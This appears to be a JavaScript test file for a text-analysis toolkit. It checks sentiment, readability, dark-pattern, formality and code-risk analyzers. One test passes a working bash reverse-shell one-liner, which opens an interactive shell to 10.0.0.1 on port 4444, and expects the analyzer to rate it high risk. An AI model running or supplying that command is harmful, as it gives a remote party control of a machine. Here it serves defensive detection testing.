import { test } from 'node:test';
import assert from 'node:assert/strict';
import { analyzeSentiment } from '../src/lib/sentiment.js';
import { analyzeReadability } from '../src/lib/readability.js';
import { detectDarkPatterns } from '../src/lib/darkPatterns.js';
import { analyzeFormality } from '../src/lib/formalityAnalyzer.js';
import { analyzeCode, detectLanguage } from '../src/lib/codeAnalyzer.js';

test('sentiment distinguishes positive and negative text', () => {
  const pos = analyzeSentiment('This is a wonderful, great and happy day');
  const neg = analyzeSentiment('This is a terrible, awful and horrible disaster');
  assert.ok(pos.normalizedScore > 0, JSON.stringify(pos));
  assert.ok(neg.normalizedScore < 0, JSON.stringify(neg));
  assert.ok(neg.negativeWords.length > 0);
});

test('readability returns bounded Flesch scores', () => {
  const r = analyzeReadability('The cat sat on the mat. It was a sunny day.');
  assert.ok(r.fleschEase >= 0 && r.fleschEase <= 100);
  assert.equal(r.sentenceCount, 2);
  assert.ok(typeof r.gradeLabel === 'string');
});

test('dark patterns detect conspiracy and urgency framing', () => {
  const r = detectDarkPatterns("Share before deleted! They don't want you to know about the cover-up.");
  const cats = r.detected.map((d) => d.category);
  assert.ok(cats.includes('urgency'));
  assert.ok(cats.includes('conspiracy'));
  assert.notEqual(r.riskLevel, 'low');
  assert.equal(detectDarkPatterns('').matchCount, 0);
});

test('formality scores formal prose above slang', () => {
  const formal = analyzeFormality('According to the published analysis, the investigation confirmed approximately 40 percent of cases.');
  const informal = analyzeFormality("lol gonna be honest tbh this stuff is kinda wild!! omg I'm done");
  assert.ok(formal.score > informal.score, `${formal.score} vs ${informal.score}`);
});

test('code analyzer detects languages', () => {
  assert.equal(detectLanguage('#!/bin/bash\nsudo chmod +x a.sh'), 'bash');
  assert.equal(detectLanguage('import os\ndef main():\n    print("hi")'), 'python');
  assert.equal(detectLanguage('$x = Get-Process\nWrite-Host $x'), 'powershell');
  assert.equal(detectLanguage(''), 'unknown');
});

test('code analyzer flags a reverse shell as high risk', () => {
  const r = analyzeCode('#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1');
  assert.equal(r.language, 'bash');
  assert.ok(['high', 'critical'].includes(r.riskLevel), JSON.stringify(r.findings.map((f) => f.label)));
});

test('code analyzer treats benign code as low risk', () => {
  const r = analyzeCode('import math\nprint(math.sqrt(16))');
  assert.ok(['none', 'low'].includes(r.riskLevel), r.riskLevel);
});
